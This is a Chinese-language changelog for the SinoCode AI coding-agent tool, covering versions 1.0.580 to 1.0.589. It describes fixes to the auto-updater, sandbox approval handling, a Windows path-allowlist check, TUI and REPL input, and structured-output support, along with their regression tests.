- 新增 `sinocode-evals` 复杂代码任务压测集（`stress_tasks`，6 个确定性用例）与
  `run_stress` 入口，harness 增对应回归；补全此前缺失的模块实现使全量编译通过。

### 质量门
- `cargo fmt --all -- --check` / `cargo clippy`（改动 5 crate，`-D warnings`）全过。
- `cargo test`（core/models/tools/evals/cli）全绿，0 failed；`check-wiring.ps1` 接线契约通过。

## [1.0.589] — 2026-11-20

### 修复：Windows 自动更新解包不再依赖 PowerShell 模块自动加载

**问题**：TUI 自动更新安装新版时 `Expand-Archive` 报
`CouldNotAutoloadMatchingModule`（`Microsoft.PowerShell.Archive` 模块无法自动加载），
自动安装失败、只能手动更新。模块文件本身完好、普通 shell 里可正常运行——根因是
sinocode 进程继承的 PowerShell 环境里模块自动加载不可用；且 PowerShell 5.1 的
中文 stderr 按 OEM 码页写出、按 UTF-8 读是乱码，报错难以辨认。

**修复**（`updater.rs::extract_zip_to`，零新依赖）：
- 主路径：按系统全路径显式 `Import-Module` Archive 模块，不再依赖
  PSModulePath/自动加载；输出编码设 UTF-8（报错不再乱码）；加 `-ErrorAction Stop`
  （A/B 实测：非终止错误不会让 powershell 以非零码退出，会把失败伪装成成功、
  跳过回退）。
- 回退路径：PowerShell 整体不可用时退化 `%SystemRoot%\System32\tar.exe`
  （Win10 1803+ 自带的 bsdtar，支持 zip 解包；走全路径避开 Git 自带的 GNU tar，
  它不认 zip）。非 Windows 的 `unzip` 语义不变。

**证据**：本机以禁用自动加载方式复现同类报错（含 GBK 乱码）；新命令在同样环境
显式加载成功；极端环境模拟（连 `Test-Path` 等核心 cmdlet 都缺失）下 tar 回退
独立解包成功。

**回归测试 +4**：两条解包路径各一、含空格/单引号路径端到端、坏 zip 必须双路
报错（防假成功）。updater 42 条测试全过，`clippy -p sinocode-cli --all-targets
-- -D warnings` 零告警。

### 质量门

- `cargo fmt --all -- --check` / `cargo check --workspace --all-targets` /
  `cargo clippy --workspace --all-targets -- -D warnings` 全过。
- `cargo test --workspace`：**4,788 passed / 0 failed / 21 ignored**。
- `cargo test -p sinocode-tools --test mcp_conformance` 基线通过；
  `scripts/check-wiring.ps1` 64 条接线契约全满足、零引用棘轮通过；
  `cargo metadata --locked` 锁文件一致。
- GUI：`npm run typecheck` 通过；`npm run test` 37 文件 / 476 passed / 1 skipped；
  Playwright e2e 5/5 通过。源码体积棘轮通过（661 文件）。

## [1.0.588] — 2026-11-19

### 并发会话修复（已提交，随本版发布）

- 修复命令模板 `$` 分支与 hook `if` 条件切片 panic、Context 策略 CRLF 偏移错位
  （`structured_edit.rs` / `plugins::commands` / `plugins::hooks` + 回归测试）。
- 修复 Distill 模式长度下界为 0 时 `windows(0)` panic（`distill.rs` + 回归测试）。

### 动态推理能力适配：网关声明支持 reasoning 的模型不再被静态目录漏判

**问题**：`effective_reasoning_effort` 用静态 `model_catalog::supports_reasoning` 作能力门槛，
聚合网关（magpie）`/v1/models` 明确声明 `reasoning: true` 的模型（如
`raccoon/sn-qwen4-max-p`）因未进静态目录被一律判为不支持，永不发送 `reasoning_effort`。
此外 `ladder_for` 对这类"其他模型"返回空阶梯，第三道门槛也挡死。

**修复**：
- provider trait 新增 `list_models_with_capabilities`（默认组合旧方法，OpenAI 兼容
  provider 一次 `GET /models` 同时解析模型名与能力声明，multi_key / 各变体委托）；
- `CachedCatalog` 增加 `reasoning_models`，`router.provider_supports_reasoning` 提供
  「静态目录 ∪ 网关动态声明」查询，带 provider 前缀的保存值先剥前缀再比对；
- `effective_reasoning_effort` 与 TUI 三处能力提示改用并集判定；空阶梯时用保守阶梯
  （None/Low/Medium/High，不含 xhigh/max）兜底；
- 推理前 `refresh_catalog` 懒刷新（TTL 内零网络），失败维持既有静态回退/重试语义。

**边界**：本次改造让项目能正确识别并向"网关声明支持"的模型发送思考参数；但当前
magpie 的 qwen4 经实测对任何 reasoning 参数都返回 `reasoning_tokens: 0`——该模型
此刻不产出思考，属网关侧行为，代码改造不能凭空生成思考内容。

**回归测试**：`catalog_capabilities_extract_reasoning_from_gateway_declarations`、
`provider_supports_reasoning_unions_static_and_dynamic_catalog`（含带前缀用例）、
`test_effective_reasoning_effort_from_dynamic_catalog_capability`（端到端）。
**接线契约 +2（共 64 条）**：`dynamic-reasoning-catalog`、`dynamic-reasoning-effort`。

## [1.0.587] — 2026-11-19

### 沙箱审批链路两处配对缺陷：Ask 项结果串位 + 子代理路径缺 tool_result（API 400）

**根因一（结果串位）**：`process_tool_calls` Phase 1 的沙箱 `Ask` 分支把调用汇入
`pending_permission_denied` 后直接 `continue`，**不占 `pending` 下标**；Phase 3 按
`pending.into_iter().enumerate()` 的 idx 取 `tool_calls[idx].id`，于是同批 Ask 项之后
的所有结果整体前移、挂到别人的 id 上，而 Ask 项自己缺配对 tool_result——下一次请求
直接被 provider 判 400。修复：新增 `Pending::AwaitApproval` 占位变体，Ask 分支 push
占位、Phase 3 消费但不输出（结果仍由审批通过后的重执行路径补发），索引对齐恢复。

**根因二（无审批通道路径悬空）**：`run_single`（子代理单轮）只调
`process_tool_calls`，没有 `run_loop` 的 `WaitingApproval` 分支消费审批队列；Ask 项
的 tool_result 永远无人补，且队列跨轮累积。修复：新增
`AgentLoop::deny_unapprovable_permission_requests`（`hooks_sandbox.rs`），与
`run_loop`「未设置审批通道，自动拒绝」同口径——就地给模型明确的拒绝反馈
（说明需授权原因、引导改用无需授权操作）并清空队列；`run_single.rs:751` 在
`process_tool_calls` 后接线。

**回归测试**：`test_process_tool_calls_keeps_index_alignment_when_sandbox_asks`
（严格模式沙箱 + 真实 `process_tool_calls`：Ask 项不产出结果、后续 read_file 结果
挂自己的 id、无审批通道时就地终结补拒绝反馈并清队列）。

### Windows 白名单前缀比较丢盘符：`D:\proj` 命中 `C:\proj`（严格模式跨盘绕过）

**根因**：`permission.rs::path_starts_with_ci` 的 Windows 分支只收集
`Component::Normal` 段做大小写不敏感比较，`Prefix`（盘符/UNC）与 `RootDir` 被整体
丢弃——不同磁盘同一相对路径互相命中，严格模式 `allowed_paths` 被跨盘绕过。
**修复**：逐组件 zip 比较，`Prefix` / `RootDir` / `CurDir` 必须同型且相等
（盘符/UNC 前缀大小写不敏感），候选更长（子路径）仍算命中。
**回归测试**：`allowlist_prefix_compares_drive_and_root`（同盘子树命中、兄弟目录
不命中、跨盘不命中、UNC 共享名不同不命中、盘符根只放行本盘）。

### 计划步骤名判定两处缺陷：多字节切片 panic + 空后缀误杀有效步骤

**根因**：`review.rs::is_generic_step_name` 用 `pos + 2` 当字节偏移切「步骤」后缀，
但「步骤」是 3 字节汉字——切点落在字符中间直接 panic（步骤名含「步骤」且长度 > 8
即必现，前一条 `chars().count() <= 8` 兜不住）；且 `all()` 对空串恒真，名字以
「步骤」结尾（如「执行数据库迁移全部步骤」）被误判为通用名静默丢弃。
**修复**：按 `"步骤".len()` 跳过整词 + 显式排除空后缀。
**回归测试**：`test_generic_step_name_handles_multibyte_prefix_without_panic`。

### 接线契约 +3（共 61 条），逐条负向实证

- `single-run-approval-deny`：`run_single.rs` 必须消费审批队列（minFiles=1）。
- `sandbox-ask-index-alignment`：`Pending::AwaitApproval` 的 push 与 match 两处
  都要在（同文件 minHits=2）。
- `step-name-multibyte-slice`：字节偏移必须用 `"步骤".len()`（minFiles=1）。

三条均做过摘线负向验证（整行删除/改回 `+ 2` 后门禁分别报失败，恢复后通过）。

**验证**（AGENTS.md §2 全序）：`cargo fmt --check` / `cargo check --workspace
--all-targets` / `clippy -D warnings` 零告警；`cargo test --workspace` 全绿
（core 2418 passed，sandbox 93 passed 等）；`mcp_conformance` 基线通过；
`check-wiring.ps1` 61 条契约 0 失败、零引用棘轮 29/29 无新增；
`cargo metadata --locked` 通过；GUI typecheck + vitest 37 文件 476 passed /
1 skipped；Playwright e2e 5 passed。

### 进度检查提示反复触发（12:30 GUI 会话）：nudge 自造空转循环 + 子代理 schema 被截断 + 直连分支双前缀 400

**根因一（nudge 自造循环）**：`run_loop.rs` 的自适应进度检查在注入提示时清空了
`consecutive_no_content_iterations` 与 `last_no_content_tool_signature`，下一轮相同调用被当成
「工具调用变化」重置计数、`adaptive_nudge_done` 复位——每累加到半阈值（4）就再提示一次，
硬停阈值（8）永远够不到，文案还硬编码「第 1 次」。12:30 GUI 会话实测 iter 16/34/39/44/49
共 5 次提示全是「第 1 次」。**修复**：不再清空计数/签名，让计数爬到阈值走既有切模型/停止
升级路径；文案如实显示第 N 次并告知不会归零（`build_progress_check_nudge`）。

**根因二（子代理 schema 被截断）**：`registry/mod.rs::short_hint` 在首个中文标点截断再取
18 字，把 `run_subagents_parallel` 的 `；tasks=[{prompt,...}]` 参数形状整段砍掉。模型思考流
明确写「tool list doesn't give me the schema ... Risky」，于是在派发前空转 40+ 轮。
**修复**：上限提升 128（实测 13 个 snippet 最长 115 字 + 余量），短句整句保留、超长仅在
完整标点边界截断，UTF-8 安全。

**根因三（直连分支双前缀）**：路由推理失败回退到 `step_infer_with_provider` 时，把
`default_model` 保存值 `magpie/raccoon/sn-qwen4-max-p` 原样发给 API（网关期望裸名
`raccoon/sn-qwen4-max-p`），HTTP 400「模型不存在」引发 12:35 连锁模型切换。router 分支有
剥前缀，直连分支漏了。**修复**：与子代理同口径用 `router.effective_wire_model()` 剥前缀。

**回归测试**：`test_progress_check_nudge_reports_real_count`、
`short_hint_preserves_whole_sentences_and_cuts_at_boundary`、
`deferred_index_keeps_parameter_shape_for_subagent_tool`、
`test_effective_wire_model_strips_prefix_even_when_prefixed_name_is_listed`。
**接线契约 +1（共 62 条）**：`direct-wire-model`（精确 needle，负向实证：删线后 exit 1、恢复 exit 0）。

**验证**：`cargo fmt --check` / `clippy -D warnings` / `cargo test --workspace` /
`check-wiring.ps1` 62 契约 / `cargo metadata --locked` 全部通过；前端未改动按规则跳过。

## [1.0.586] — 2026-11-18

### 更新检查：Gitee API 匿名限流时走 tags.atom 匿名兜底（不再静默/报 403）

**问题证据**（用户 2026-11-18 实测）：本机无 `GITEE_TOKEN` 的 1.0.583 TUI 一直
不提示可升级版本；手动检查则直接报 403。实测 Gitee `/releases` API 对匿名请求
返回 `HTTP 403 Rate Limit Exceeded`（直连、浏览器 UA、其它公开仓库同样 403；
带 token 返回 200）。旧实现把非 2xx 静默当「无更新」，GUI 则把 `HTTP 403` 原文
弹给用户 —— 没有 token 的用户两条路径都不可用。

**改动的兜底链路**（两个匿名可读端点，实测均 200）：
- `tags.atom`：匿名 XML，含全部版本 tag（`parse_versions_from_atom` 解析、降序、去重）。
- 每个 release 的 `SHA256SUMS.txt`：匿名 302→200，清单行即附件名
  （`assets_from_sums` 按 Gitee 附件路径约定还原下载 URL；size 记 0）。

具体：
- `crates/sinocode-cli/src/updater.rs`：新增 `check_for_updates_via_atom`；
  `check_for_updates` 在 API 失败时改走它（只试比当前版本新的 tag，最多
  `ANON_FALLBACK_MAX_TAGS=10` 个），不再静默返回无更新。
- `gui/src-tauri/src/update.rs`：新增 `fetch_releases_via_atom` +
  `release_json_from_sums`；`check_update` 在 API 失败时用兜底结果参与既有
  平台过滤。兜底也失败时的错误文案改为可操作提示（不再直接甩 `HTTP 403`）。
- 两处 atom 解析都按标签片段提取（`<entry><title>v1.0.590</title>` 同行时
  旧写法会漏解析，回归测试已覆盖）。
- 新增单元测试 5 条（atom 解析 / 清单还原 / 平台过滤 / 候选裁剪 / GUI 兜底构造）
  + 1 条 `#[ignore]` 真实网络冒烟（`live_check_update_fallback`，实测匿名 403
  下发现 v1.0.585、附件 2 个）。

### REPL 多行输入改为单缓冲编辑（Validator 驱动），与 TUI 键位语义对齐

- `crates/sinocode-cli/src/completer.rs`：新增 `multiline_body` /
  `multiline_incomplete`；`Validator` 实现改为「未闭合多行块返回
  `ValidationResult::Incomplete`」——整块草稿留在同一 rustyline 缓冲里编辑：
  未闭合时 Enter 换行继续输入，闭合标记（```` ``` ```` / `'''` / `--`）行出现后
  Enter 提交整块；块内 ↑/↓ 移行、首/末行边界翻历史（rustyline 默认语义），
  与 TUI 一致。未闭合时行内 hint 提示结束标记。
- `crates/sinocode-cli/src/interactive.rs`：删除旧的逐行多行模式（`in_multiline`
  / `multiline_buffer` 与 `sinocode..` 提示符切换）；收到闭合块后剥掉首尾标记行，
  正文作为一条消息发送。保留发送路径的 pinned-future + Ctrl+C 取消语义。
- `crates/sinocode-cli/src/tui/keymap.rs`：帮助文案与实际行为对齐（首行 ↑ /
  末行 ↓ 翻历史，不再声称"总是滚动对话"）。
- `crates/sinocode-cli/src/tui/tests.rs`：新增多行草稿的边界翻历史回归测试
  （块内移行不翻历史 / 首行 ↑ 翻历史且草稿暂存 / 末行 ↓ 还原草稿 / 边界无历史
  时回退滚动）。

**验证**：`cargo fmt --check` / `cargo clippy --workspace --all-targets -- -D warnings` /
`cargo test --workspace`（4761 passed）/ `mcp_conformance` / `check-wiring.ps1`
（58 条契约 0 失败）/ `cargo metadata --locked` / 前端 `typecheck` + `test`
（476 passed）/ `e2e`（5 passed）全绿。

## [1.0.585] — 2026-11-18

### 更新检测按「平台 × 使用形态」过滤：只提示本机装得上的版本

**问题证据**（用户 2026-11-18 指出）：CLI/TUI 的 `pick_latest_release` 与 GUI 的
`decide_update` 都只比较版本号，不检查该 release 是否带本平台可安装附件。
Windows 连发新版而 macOS 未跟随时，macOS 用户会被提示「可升级」到一个只有
Windows 包的版本，直到安装阶段才失败；CLI 侧更危险：`find_platform_asset`
第三轮回退用 `name.contains("sinocode")`，macOS/Linux 会把
`SinoCode_CLI_<v>_win64.zip` 当「通用二进制」选中——装错平台。

**改动**：

- `crates/sinocode-cli/src/updater.rs`：
  - `check_for_updates` 改为 `pick_latest_installable_release(releases, os, arch)`：
    只在**带本平台 CLI 便携包**的 release 里选最高版本；找不到就 `Ok(None)`
    （不提示），而不是提示一个装不上的版本。
  - `find_platform_asset` 拆出平台参数化的 `find_platform_asset_for(os, arch)`：
    明确排除 GUI 安装器形态（`.dmg` / `.pkg` / AppImage / `.deb` / `.rpm` / `.msi`）；
    第三轮回退要求文件名不含**其它平台**标记（`mention_other_platform`），杜绝
    macOS 选中 win64.zip。
  - `/releases` 翻页拉全（per_page=100 × 最多 5 页）：分平台过滤后，本平台能装的
    最新版可能落后 20 条之外；旧实现固定 20 条单页会漏检。
  - `check_for_updates_with_url` 同步套用平台/形态过滤。
- `gui/src-tauri/src/update.rs`：
  - `decide_update` → `decide_update_for_os(current, releases, os)`：只在**带本平台
    GUI 安装器**的 release 里选最高版本；全部不适配时返回
    `update_available=false`（UI 显示「已是最新」，不是错误弹窗）。
  - 安装器判定提取为 `is_gui_installer_for_os`；CLI zip 归属也按平台限制
    （`is_cli_zip_for_os`），跨平台 zip 不再出现在下载 URL。
  - 无更新时 `latest_version` 回报当前版本，避免 UI 显示比当前更旧的「最新版本」。
- `scripts/check-wiring.ps1`：新增 2 条契约
  （`update-cli-platform-filter` / `update-gui-platform-filter`），防止退回只看版本号。
- 新增回归测试：CLI 4 条（三平台精确匹配 / 拒绝跨平台回退 / GUI 安装器不算 CLI 包 /
  平台缺口选择），GUI 3 条（平台缺口选择 / 安装器形态判定 / 无适配版本返回 None）。

**验证**：`cargo fmt --check` / `cargo check --workspace --all-targets` /
`cargo clippy --workspace --all-targets -- -D warnings` / `cargo test --workspace`
（4750 passed）/ `mcp_conformance` / `check-wiring.ps1`（56 条契约 0 失败）/
`cargo metadata --locked` / 前端 `typecheck` + `test` 全绿。

## [1.0.584] — 2026-11-18

### 自动更新：澄清旧版客户端 SHA256 假失败，加固 Gitee size=null 缓存复用

**问题证据**：用户升级 v1.0.583 时报「自动安装失败，SHA256 校验和不匹配，期望
`9a82da8...`、实际 `7ad3feb...`」。下载两个附件独立重算后确认：期望值是
`SinoCode_1.0.583_x64-setup.exe`（SHA256SUMS 第 1 行），实际值是
`SinoCode_CLI_1.0.583_win64.zip`（第 2 行）——发布侧校验和完全正确，zip 未损坏。
根因是旧版客户端（≤ v1.0.581）的 `verify_sha256_file` 不按文件名选行、拿清单首行
哈希去比 zip，必然失配；该缺陷已在 `74e12130`（随 v1.0.582/583 发布）修复，
发布的 v1.0.583 exe 已只含修复后校验器。

**改动**：

- `scripts/publish.ps1`：SHA256SUMS.txt 改为 CLI zip 在前、NSIS 安装包在后。仍停留
  旧版的客户端取「首行」时拿到的是 zip 哈希，可直接自更新到新版本（前向兼容），
  无需手动升级；新版校验器按文件名选行，顺序无关。
- `crates/sinocode-cli/src/updater.rs`：新增 `decide_download_cache` 纯函数。Gitee
  `GET /releases` 对附件返回 `size: null`（2026-11-18 实测 v1.0.583 全部附件为 null →
  反序列化为 0），旧逻辑 `downloaded >= size` 在 size=0 时对任何残留临时文件都成立，
  会把截断/损坏的包当成「已完整下载」直接 staged；校验行缺失时还会跳过校验，
  损坏 payload 会在重启时写进 sinocode.exe。现在 size 不可信时一律全新下载。
- 新增 2 条回归测试（size=null 不复用缓存 / 可信 size 的复用-续传-重下三分支）。

**验证**：`cargo fmt --check` / `cargo check --workspace --all-targets` /
`cargo clippy --workspace --all-targets -- -D warnings` / `cargo test --workspace`
（4743 passed）/ `mcp_conformance` / `check-wiring.ps1`（54 条契约 0 失败）/
`cargo metadata --locked` / 前端 `typecheck` + `test`（476 passed）/
`test:e2e`（5 passed）全绿。

## [1.0.583] — 2026-11-18

### 文档清理：删除已完成且路径全部失效的提升方案文档，修正失效源码引用

**根因**：`docs/improvements-vs-pi.md` 的 10 个条目已全部标注「本轮已实施」，
但其引用的源码路径**全部失效**——`crates/sinocode-core/src/agent.rs` 已拆为
`agent/` 目录、`E:\develop\sinocode-ref\pi-app` 参考树在本机不存在、
`ChatPanel.ts` / `SymbolSearch.ts` 实为 `.tsx`。这类「结论已过期、路径指不到」
的文档会误导后续会话按错路径取证（本轮 `docs/improvement-plan-2026-11-17.md`
的候选核实就踩到同类问题）。

**改动**：

- 删除 `docs/improvements-vs-pi.md`（98 行，`git rm`，可从 git 历史恢复）；
  删除前确认全仓除 `CHANGELOG.md` 两处历史引用外零引用。
- `CHANGELOG.md` 中该文档的两处历史引用改为不含文件名的表述（保留历史记录语义）。
- `docs/improvement-plan-2026-11-17.md`：`crates/sinocode-tui/src/tui/engine_adapter.rs`
  → `crates/sinocode-cli/src/tui/engine_adapter.rs`（TUI 自 v1.0.45x 起并入 cli crate）；
  「流式 JSON schema」一行的取证结论标注为**接线前状态**，避免与同日已接线的事实矛盾。
- `docs/mcp-oauth-assessment.md`：数据来源 `crates/sinocode-tools/src/mcp.rs`
  → `crates/sinocode-tools/src/mcp/`（已拆为目录）。

**保留判定**（不是所有文档都该删）：其余 16 份 docs 文件均有活跃引用——
`json.md` / `rpc.md` / `sdk.md` / `mcp-conformance.md` / `system-prompt-contract.md`
被源码或 CI 引用为契约；`pi-gap-analysis-2026-10.md` 被 `scripts/check-wiring.ps1`
与 CI 引用；`plan-script-tool.md` / `plan-async-tool-result.md` /
`plan-task-graph-conversation-mapping.md` 被生产源码注释引用；`tui-pi-improvement-plan.md`
仍含未实施项（P2/P4 主题、选区复制等）。

**验证**：`pwsh ./scripts/check-wiring.ps1` — 54 条契约 0 失败，零引用模块 29 项
= 基线 29 项；删除后 `git grep improvements-vs-pi` 零命中。

## [1.0.582] — 2026-11-18

### 结构化输出（JSON / JSON Schema）接线：从零引用死代码变为可用能力

**问题证据**：`crates/sinocode-models/src/structured_output.rs`（829 行）此前全仓只有
`lib.rs` 的 `pub mod` / `pub use` 与自身测试引用，登记在
`scripts/wiring-baseline.json`；`docs/pi-benchmark-deep-dive-2026-10-24.md:1622`
记录「structured_output 无调用」。同时旧实现的 `fix_json_errors` 用全局正则
`,\s*(\}|\])` 修尾随逗号，**不区分字符串内外**：`{"s": "a,}", "n": 1,}` 会被改成
`{"s": "a}", "n": 1}`——仍是合法 JSON，`parse` 返回 `valid: true`，但数据已被
静默破坏。

**改动**：

- `structured_output.rs` 重写（829 → 584 行）：自动修复只删除**字符串之外**的尾随
  逗号且修复结果必须仍为合法 JSON，否则判失败；Schema 校验委托 `jsonschema` crate，
  删除手写子集；不注入 prompt、不改写响应、不重试（只读校验）。
- `ChatRequest` 新增 `structured_output: Option<StructuredOutputConfig>`（默认
  `None`，协议 wire 字节不变）与 `with_structured_output` builder。
- `ModelProvider` 新增 `structured_output_support()`（默认 `None`）与
  `ensure_structured_output_supported()`：**越档请求在发送前显式报
  `UnsupportedFeature`**，杜绝「静默丢约束后照常发送」。
- OpenAI 兼容族：官方 `api.openai.com` 声明 `JsonSchema`，其余兼容端点保守声明
  `Json`；`build_request_body`（`chat` / `chat_stream` 共用）只在档位覆盖时写
  `response_format`。DeepSeek / Qwen / Zhipu / OpenRouter / Groq / Ollama 委托内部
  `OpenAiProvider`。
- Gemini：声明 `JsonSchema`，写入 `generationConfig.responseMimeType` /
  `responseSchema`，写入前剔除 Gemini 不识别的关键字（`$schema` /
  `additionalProperties`）；两个入口同样过能力校验。
- Anthropic：Messages API 无 `response_format` 等价物，`chat` / `chat_stream`
  对携带约束的请求显式报 `UnsupportedFeature`。
- 真实生产调用点：`goal_gate.rs` 的 judge 调用按 provider 档位附 JSON 约束，并用
  `StructuredOutputParser` 做只读校验（失败只 warn，判定仍走既有降级语义）。
- 门禁：`scripts/check-wiring.ps1` 新增 4 条契约（三家入口能力校验 / OpenAI 与
  Gemini 请求体注入 / goal gate 生产请求方），`structured_output` 已从零引用基线移除。

**验证**：`cargo test -p sinocode-models --lib`（400 passed，含新增 OpenAI 8 例、
Gemini 4 例、Anthropic 2 例）；`pwsh ./scripts/check-wiring.ps1`（54 条契约 0 失败，
基线 29 项与实测 29 项一致）。

### 自定义命令模板参数语义对齐 Pi（不新建平行模块）

**核实结论**：Pi `prompt-templates.md` 与存活实现 `crates/sinocode-plugins/src/commands.rs`
（已接入 CLI `cli/src/slash/mod.rs` 与 GUI `gui/src-tauri/src/commands/chat.rs`）基本重叠：
目录加载、YAML frontmatter、`$ARGUMENTS` 展开都在。唯一真实差距是参数分词与切片。
早期为对齐 Pi 建的平行模块 `prompt_templates.rs` 已于 v1.0.416 删除（重复实现），
本次按旧结论「位置参数加到活的 `commands.rs`」补齐，**不复活第二个模块**。

**改动**（`commands.rs`）：

- `$1..$9` / `${N}` 改为 **shell 风格引号分词**：引号只在参数开头生效，词中撇号
  保持文本（`doesn't` 不进入引用态）；引号内 `\"` / `\'` 保留对应引号；未闭合引号
  按文本保留。
- 新增 `${@:-默认}`（全部参数为空时取默认）、`${@:N}` / `${@:N:L}` 切片。
- `$ARGUMENTS` / `$@` 仍原样展开（生态兼容，不重新分词）。
- 未知 `$` 形态原样保留的既有语义不变。

**验证**：`cargo fmt --all -- --check`；`cargo test -p sinocode-plugins`
（276 单测含新增 `quoted_arguments_are_split_like_pi` / `at_slice_and_default_forms`，
集成测试全过）。

### GUI 流式工具参数预览：大参数工具不再等整段 JSON 收完才出现卡片

**缺口证据**：core 早就发 `AgentStreamEvent::ToolCallDelta`（`stream_inference.rs`），
但该能力默认关闭（`agent/mod.rs:1915-1920`），全仓只有 TUI 打开
（`tui/engine_adapter.rs:485`）。GUI 侧既没有开启，前端也没有对应事件类型——用户写
`write_file` / `edit_file` 这类大参数工具时，模型还在吐参数，界面却一片空白，直到
`tool_call_started` 才突然出现卡片。ZCode 对应设计见
`docs/streaming-tool-input-preview.md` 与 `docs/performance/streaming-tool-input-backpressure.md`。

**改动**：

- `gui/src-tauri/src/commands/chat.rs`：`agent_config.emit_tool_call_delta = true`；
  事件循环按 `index` 在 100ms 窗口内合并片段（拼接语义不变、零丢失），非增量事件到达前
  先冲刷，通道关闭/排空模式也冲刷，避免尾片段丢失。
- 前端 `tool_call_delta` 事件类型与映射（`useAgent.ts`、`types/index.ts`）；
  `chatTransformers.appendEvents` 建「调用中」预览卡（`streamIndex`/`streamingArgs`），
  **只拼接不解析**（逐 delta 重解析累计 JSON 是 O(n²)）；`tool_call_started` 就地升级为
  权威参数（覆盖半截 JSON，不产生第二张卡，`ask_user` 复用同一位置）；
  `finalizeFinishedTurn` 把断流遗留的预览卡标 `interrupted`。
- 卡片显示「参数生成中 · 已生成字符数」+ 末尾 160 字符。
- 接线契约新增 `gui-tool-call-delta`（needle `emit_tool_call_delta = true`）。
- 方案与候选清单见 `docs/improvement-plan-2026-11-17.md`。

**边界**：预览阶段不执行任何工具、不落盘（`should_persist=false`）、不进入压缩/重放；
`tool_call_started` 仍携带权威完整参数，权限检查与执行时机不变。

**验证**：`npm run typecheck`；`chatTransformers.test.ts` 160 用例（新增 4 条）；
`cargo check` / `cargo clippy -D warnings`；`check-wiring.ps1`；全量 `cargo test` /
`npm run test`。

### 自动更新链路修复：v1.0.580/581 的自动安装在真实发布附件下从未成功过

对 v1.0.579–581 改动的复查发现 updater 三个叠加缺陷（goal gate 批次豁免、
每轮完成总结、浅色主题、消息 id/条目树等其余改动复核无问题）：

- **SHA256SUMS 多行清单解析错误（根因，自动更新必失败）**：publish.ps1 上传的
  `SHA256SUMS.txt` 是两行（NSIS 安装包在前、CLI zip 在后），而
  `verify_sha256_file` 拿整段文本的**第一个 token** 当期望哈希——CLI zip 永远
  对上安装包的哈希，校验必失败；失败还会删掉已下载完整的临时文件，下个周期
  重新全量下载再失败，无限循环。新增 `expected_sha256_for` 按附件名选行
  （兼容单哈希 `.sha256`、`*filename` 二进制模式标记、路径前缀、大小写），
  清单缺本附件行时跳过校验并告警，不拿别的文件哈希硬比。
- **`find_platform_asset` 会选中 NSIS 安装包**：真实 Windows 附件是
  「`SinoCode_<v>_x64-setup.exe` + `SinoCode_CLI_<v>_win64.zip`」两件套，
  旧逻辑按平台关键词命中即返回，Gitee 附件序里 setup.exe 在前时 staging 会把
  **安装器**当主程序落位（重启后弹安装向导而非运行 CLI）。改为三轮选择：
  平台关键词+便携归档 → 平台关键词+裸二进制 → 通用兜底，全程排除
  setup/installer/uninstall 与校验和/文本附件。
- **`--auto-update` 旧 bat 路径会把 zip 字节写成 exe**：`install_update_windows`
  的 .bat 把下载产物**原样** move 成 sinocode.exe——zip 形态下重启即「不是
  有效的 Win32 应用程序」。`download_and_install` 改为委托 staging 体系
  （与 TUI/REPL 周期任务同一路径），删除 `install_update` /
  `install_update_windows` / `install_update_unix` 死路径（约 140 行，
  `git show b52bd36b:crates/sinocode-cli/src/updater.rs` 可恢复）。
- **pending 应用限定交互式入口**：`apply_pending_update` 原来在 headless /
  rpc / mcp-server / `-m` 启动时也执行并往 stdout 打一行人类提示，污染
  JSONL/MCP 协议流。现仅 REPL / `--tui` 入口应用（口径同欢迎横幅但不要求
  tty），机器模式的 pending 保留到下次交互启动。
- **回归**：新增 `test_verify_sha256_multiline_sums_picks_matching_line`
  （复现两行清单首行是安装包哈希的真实布局）与
  `test_find_platform_asset_prefers_portable_zip_over_nsis_setup`；
  check-wiring 新增 `update-sha256-per-asset` 契约（minHits=2）。

## [1.0.581] — 2026-11-17

### 自动更新 staging 落盘不阻塞 async 执行器

- **背景**：v1.0.580 新增的「打开期间自动更新」在 `stage_pending_update` 里把下载、
  SHA256 校验、zip 解包（15MB 约 1-3s）、写元数据全部串在 async 函数中同步执行；
  解包与落盘这段同步盘 I/O 会阻塞 tokio 执行器上的其它任务（违反 `AGENTS.md` §5
  「避免在 async 执行器上做同步阻塞 I/O」）。
- **改法**：网络 I/O（下载 zip / 下载 SHA256 校验和）留在 async；抽出
  `stage_files_blocking`（SHA256 校验 → 建 staging 目录 → 解包/落位 → 写
  `version.txt` / `source_exe.txt`），经 `tokio::task::spawn_blocking` 调度并在
  `.await` 处 join。清理语义（校验失败删临时文件、解包失败删目录、缺主程序报错）
  与重跑幂等保持不变，纯执行模型优化、无行为变化。

### 文档勘误

- 更正 v1.0.579 段对 `/branch` 归一行的描述：原写「修复别名静默失败」，实为
  防御性完备化——`Branch` 在当前 `slash_commands.rs` 中仅有规范名、无别名，
  `/branch` 本就命中 `"/branch"` 执行臂，补该归一行对现有行为无影响。

## [1.0.580] — 2026-11-17

### TUI / REPL 打开期间自动更新（周期检查 + 自动安装 + 重启应用）

- **背景**：此前版本检查只在启动时做一次，且仅提示「重启升级」、从不安装——
  整天开着 TUI/REPL 的用户发版后全程无感知。本版改为：打开期间每 10 分钟
  周期检查 Gitee 最新版本，发现更新即**自动完成「下载 → SHA256 校验 →
  解包到 exe 同目录 `.sinocode-update-pending/<version>/` 暂存」**，安装完成
  立即提示「新版已装，重启可应用」；下次启动 `main.rs` 第一步
  `apply_pending_update` 就地替换生效（Windows 上 rename 挪开在跑 exe +
  写入新 exe，无 bat/驻留进程；旧 exe 残留由下次启动清理）。
- **TUI**（`tui.rs`）：启动一次性检查升级为周期任务（首查立即 + 每 10 分钟）；
  新增 `UpdateInstalled` / `UpdateInstallFailed` 事件——装好：底栏常驻绿色
  「✓ vX 已装 · 重启可应用」+ 一次性 toast；安装失败：底栏保留「可用」提示 +
  toast 带失败原因与 Gitee 手动更新入口，下个周期自动重试。删除了失去发送方的
  `UpdateNotice` 事件（同版号守卫逻辑并入两个新事件）。
- **REPL**（`interactive.rs`）：同一套周期任务；结果进提示队列，**只在提示符
  边界独占控制台时打印**（不打断正在进行的输入/推理）：「✅ SinoCode vX 已装，
  重启可应用」。
- **updater**（`updater.rs`）：新增 `check_and_auto_install` /
  `stage_pending_update` / `apply_pending_update(_at)` +
  `UPDATE_CHECK_INTERVAL_SECS=600`。staging 写 `version.txt` / `source_exe.txt`：
  exe 换安装位置后错配的旧暂存自动清理（防把 A 目录的更新应用到 B 目录）；
  多版本暂存并存时取最高。`--auto-update` 旧 CLI 路径保留不动。
- **验证**：新增 4 条 staging/apply 回归（替换生效 / 错配跳过 / 无暂存 no-op /
  取最高版本）+ 2 条 TUI 事件测试；check-wiring 新增 4 条契约（`check_and_auto_install`
